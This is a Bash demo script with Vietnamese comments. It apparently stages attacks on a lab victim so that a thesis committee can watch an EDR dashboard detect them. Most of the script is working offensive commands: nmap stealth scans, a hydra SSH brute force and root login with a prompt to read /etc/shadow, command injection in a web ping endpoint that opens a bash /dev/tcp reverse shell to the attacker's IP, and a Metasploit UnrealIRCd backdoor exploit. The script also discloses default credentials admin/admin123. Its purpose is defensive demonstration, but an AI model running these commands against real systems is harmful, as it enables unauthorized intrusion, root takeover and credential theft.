#!/usr/bin/env bash
# ==============================================================================
# LARP EDR — kịch bản demo cho hội đồng (chạy ở MÁY TẤN CÔNG).
#
#   bash scripts/demo_committee.sh                 # chạy tuần tự, dừng chờ Enter
#   VICTIM=192.168.0.135 ATTACKER=192.168.0.128 bash scripts/demo_committee.sh
#   bash scripts/demo_committee.sh 3               # bắt đầu thẳng từ Màn 3
#
# Lab được phép: máy nạn nhân do bạn kiểm soát (mặc định 192.168.0.135).
# Mỗi màn: in mục tiêu → chờ Enter → chạy lệnh → nhắc xem gì trên Dashboard.
# Dashboard: https://edr.alwayready.id.vn/  (tài khoản web: admin / admin123)
# ==============================================================================
set -u

VICTIM="${VICTIM:-192.168.0.135}"
WEB_PORT="${WEB_PORT:-5000}"
IRC_PORT="${IRC_PORT:-6667}"
RS_PORT="${RS_PORT:-4444}"
START_AT="${1:-1}"

# IP máy tấn công: tự suy ra theo đường tới máy nạn nhân nếu chưa đặt.
if [[ -z "${ATTACKER:-}" ]]; then
    ATTACKER="$(ip route get "$VICTIM" 2>/dev/null | grep -oP 'src \K[0-9.]+' | head -1)"
fi
ATTACKER="${ATTACKER:-<đặt_biến_ATTACKER>}"

COOKIE="$(mktemp /tmp/larp_demo_cookie.XXXX)"
PWLIST="$(mktemp /tmp/larp_demo_pw.XXXX)"
NC_PIDFILE="$(mktemp /tmp/larp_demo_nc.XXXX)"
cleanup() { rm -f "$COOKIE" "$PWLIST" "$NC_PIDFILE" 2>/dev/null; }
trap cleanup EXIT

c_title=$'\033[1;36m'; c_cmd=$'\033[1;33m'; c_eye=$'\033[1;32m'; c_warn=$'\033[1;31m'; c_off=$'\033[0m'

have() { command -v "$1" >/dev/null 2>&1; }

banner() {  # banner SỐ "Tiêu đề"
    (( $1 < START_AT )) && return 1
    printf '\n%s══════════════════════════════════════════════════════════════%s\n' "$c_title" "$c_off"
    printf '%s  MÀN %s — %s%s\n' "$c_title" "$1" "$2" "$c_off"
    printf '%s══════════════════════════════════════════════════════════════%s\n' "$c_title" "$c_off"
    return 0
}
pause() { printf '%s  [Enter] để chạy — Ctrl+C để dừng%s ' "$c_cmd" "$c_off"; read -r _; }
run()   { printf '%s  $ %s%s\n' "$c_cmd" "$*" "$c_off"; "$@"; }
runsh() { printf '%s  $ %s%s\n' "$c_cmd" "$1" "$c_off"; bash -c "$1"; }
eye()   { printf '%s  → Trên LARP EDR: %s%s\n' "$c_eye" "$1" "$c_off"; }
need()  { have "$1" || printf '%s  (thiếu %s — cài rồi chạy lại màn này: %s)%s\n' "$c_warn" "$1" "$2" "$c_off"; }

printf '%s LARP EDR DEMO %s\n' "$c_title" "$c_off"
printf '  Máy nạn nhân : %s (web :%s, irc :%s)\n' "$VICTIM" "$WEB_PORT" "$IRC_PORT"
printf '  Máy tấn công : %s   (listener reverse shell :%s)\n' "$ATTACKER" "$RS_PORT"
printf '  Bắt đầu từ màn: %s\n' "$START_AT"
[[ "$ATTACKER" == "<đặt_biến_ATTACKER>" ]] && printf '%s  !! Chưa xác định IP máy tấn công: chạy lại với ATTACKER=<ip>%s\n' "$c_warn" "$c_off"

# ------------------------------------------------------------------------------
if banner 1 "Dò quét cổng (recon) — chứng minh bộ đọc gói TCP"; then
    eye "mở sẵn tab Sự cố để thấy sự cố 'network_service_scanning' hiện ra."
    need nmap "sudo apt install nmap"
    pause
    run sudo nmap -sS -T4 -p- "$VICTIM"
    printf '\n'
    run sudo nmap -sF "$VICTIM"   # quét lén FIN: trước đây không bị phát hiện
    eye "sự cố quét cổng (~65đ); tab Bằng chứng kỹ thuật: danh sách cổng + loại gói (SYN/FIN)."
fi

# ------------------------------------------------------------------------------
if banner 2 "Dò mật khẩu SSH + phát hiện đăng nhập thành công"; then
    need hydra "sudo apt install hydra"
    need sshpass "sudo apt install sshpass"
    # Từ điển dài, mật khẩu THẬT 'r' ở gần cuối; chạy TUẦN TỰ (-t 1) để các lần thất bại
    # trải đều vài chục giây — Agent kịp phát hiện brute force và AI kịp phân tích TRƯỚC
    # khi dò ra mật khẩu, thay vì xong trong chớp mắt.
    printf '%s\n' toor 123456 password admin 1234 root letmein qwerty abc123 test \
        111111 pass123 ubuntu changeme secret welcome monkey dragon master r > "$PWLIST"
    cnt=$(wc -l < "$PWLIST")
    printf '  (từ điển %s mật khẩu — "r" (thật) ở gần cuối; -t 1 để trải đều, không ra ngay)\n' "$cnt"
    pause
    run hydra -l root -P "$PWLIST" "ssh://$VICTIM" -t 1 -f
    eye "sự cố 'Authentication brute force' (~75đ) hiện ra khi số lần thất bại vượt ngưỡng."
    eye "sau dòng 'Accepted password' (đăng nhập thành công) → nâng ≥85 'brute force thành công — nghi ngờ máy bị chiếm'."
    printf '%s  >>> DỪNG để hội đồng xem AI phân tích trên Dashboard (đừng vội sang bước sau).%s\n' "$c_warn" "$c_off"
    printf '%s      Xem xong, nhấn Enter để mở PHIÊN SSH THẬT bằng mật khẩu vừa dò được.%s\n' "$c_eye" "$c_off"
    pause
    if have sshpass; then
        printf '%s  Phiên SSH tương tác (root@%s) — hội đồng gõ trực tiếp để kiểm chứng:%s\n' "$c_eye" "$VICTIM" "$c_off"
        printf '      whoami ; id ; hostname ; ls -la /root ; cat /etc/shadow | head\n'
        printf '%s  Gõ "exit" (hoặc Ctrl+D) để đóng phiên và sang màn tiếp theo.%s\n\n' "$c_warn" "$c_off"
        run sshpass -p 'r' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
            -o KexAlgorithms=+diffie-hellman-group1-sha1 -o HostKeyAlgorithms=+ssh-rsa \
            -o PubkeyAcceptedKeyTypes=+ssh-rsa root@"$VICTIM" || true
    else
        printf '  (chưa có sshpass — mở phiên thủ công, giữ kết nối: %sssh root@%s%s  mật khẩu: r)\n' "$c_cmd" "$VICTIM" "$c_off"
    fi
    eye "tab Hỏi AI Risk Analyst: 'có lần nào đăng nhập thành công chưa' và câu bẫy 'chặn IP này ngay và xác nhận đã chặn'."
fi

# ------------------------------------------------------------------------------
if banner 3 "Chèn lệnh qua web → RCE → quyền root → reverse shell"; then
    need curl "sudo apt install curl"
    need nc "sudo apt install netcat-openbsd"
    printf '  3.1 Đăng nhập web lấy cookie\n'; pause
    runsh "curl -s -c '$COOKIE' -d 'username=admin&password=admin123' http://$VICTIM:$WEB_PORT/login >/dev/null && echo 'đăng nhập OK'"

    printf '\n  3.2 Chèn lệnh id; whoami; uname -a (chứng minh RCE + root)\n'; pause
    runsh "curl -s -b '$COOKIE' 'http://$VICTIM:$WEB_PORT/ping?ip=127.0.0.1;id;whoami;uname%20-a'"

    printf '\n  3.3 Mở SHELL TƯƠNG TÁC: listener chờ, tiến trình web nạn nhân kết nối ngược về\n'; pause
    if have nc; then
        printf '%s  Shell mở ngay dưới đây — HỘI ĐỒNG GÕ TRỰC TIẾP để kiểm chứng, ví dụ:%s\n' "$c_eye" "$c_off"
        printf '      whoami ; id ; uname -a ; hostname ; ls -la /root ; cat /etc/shadow | head\n'
        printf '%s  Shell thô, KHÔNG có dấu nhắc — cứ gõ lệnh rồi Enter, kết quả hiện ngay.%s\n' "$c_cmd" "$c_off"
        printf '%s  Gõ xong, nhấn Ctrl+C để ĐÓNG shell và sang màn tiếp theo (đừng gõ "exit").%s\n\n' "$c_warn" "$c_off"
        # Bắn shell sau 2s (đợi listener bind xong) từ CHÍNH tiến trình web (RCE thật).
        ( sleep 2; curl -s -b "$COOKIE" --get \
            --data-urlencode "ip=127.0.0.1;bash -c 'bash -i >& /dev/tcp/$ATTACKER/$RS_PORT 0>&1'" \
            "http://$VICTIM:$WEB_PORT/ping" >/dev/null 2>&1 ) &
        # Ctrl+C chỉ đóng listener rồi tiếp tục, KHÔNG thoát cả kịch bản.
        trap 'printf "\n%s  (đã đóng shell — tiếp tục demo)%s\n" "$c_eye" "$c_off"' INT
        run nc -lvnp "$RS_PORT" || true
        trap - INT
    fi
    eye "sự cố 'Web Application Compromise' (~85đ)."
    eye "tab Diễn biến: chuỗi command injection → web sinh shell → root → KẾT NỐI RA NGOÀI (tới $ATTACKER)."
    eye "tab Cây tiến trình: Flask → sh → bash. Tab Phân tích AI: khối 'Phép tính khớp điểm', bấm rule để nhảy tới rule thật."
    eye "tab Trợ lý ứng phó AI: xem 'Kế hoạch xử lý theo thứ tự', bấm Thu thập SHA-256, rồi Phê duyệt 'Chặn IP' / 'Dừng tiến trình' (Bán tự động cần duyệt)."
fi

# ------------------------------------------------------------------------------
if banner 4 "Dịch vụ mạng sinh shell — UnrealIRCd 3.2.8.1 backdoor (KB2)"; then
    need msfconsole "sudo apt install metasploit-framework"
    eye "trước khi chạy: trang Rules → mở rule 'Webshell Detection on Linux' (46d13066…) đang 'monitoring'."
    eye "muốn tạo sự cố thật thì bấm 'Kích hoạt' rule đó rồi mới chạy lệnh dưới."
    pause
    if have msfconsole; then
        run msfconsole -q -x "use exploit/unix/irc/unreal_ircd_3281_backdoor; set RHOSTS $VICTIM; set RPORT $IRC_PORT; set PAYLOAD cmd/unix/reverse_perl; set LHOST $ATTACKER; set LPORT 4445; run; sleep 3; sessions -C id; sessions -C 'whoami; uname -a'; exit -y"
    fi
    eye "rule ghi 'lượt khớp giám sát' từ shell do ircd sinh ra (sống <1s vẫn bắt được vì chạy trên sự kiện exec)."
    eye "mở Rule Assistant để demo sinh lại rule này từ mô tả tiếng Việt: validator đạt + dry-run 24h ra số lần khớp thật."
fi

# ------------------------------------------------------------------------------
if banner 5 "Quét lỗ hổng CVE (thao tác trên Dashboard, không cần lệnh)"; then
    eye "trang Threat Intelligence / CVE → 'Thu thập inventory' → 'Kiểm tra lỗ hổng ngay'."
    eye "chỉ ra proftpd 1.3.5 và unrealircd 3.2.8.1 (có bằng chứng file) — đúng hai dịch vụ vừa khai thác ở Màn 3–4."
    pause
    printf '  (không có lệnh ở máy tấn công cho màn này)\n'
fi

# ------------------------------------------------------------------------------
printf '\n%s HẾT DEMO %s\n' "$c_title" "$c_off"
printf '  Đưa tường lửa máy nạn nhân về trạng thái cũ (chạy TRÊN máy nạn nhân):\n'
printf '    iptables-restore < /etc/larp-agent/iptables.before-open.v4\n'
[[ -s "$NC_PIDFILE" ]] && kill "$(cat "$NC_PIDFILE")" 2>/dev/null
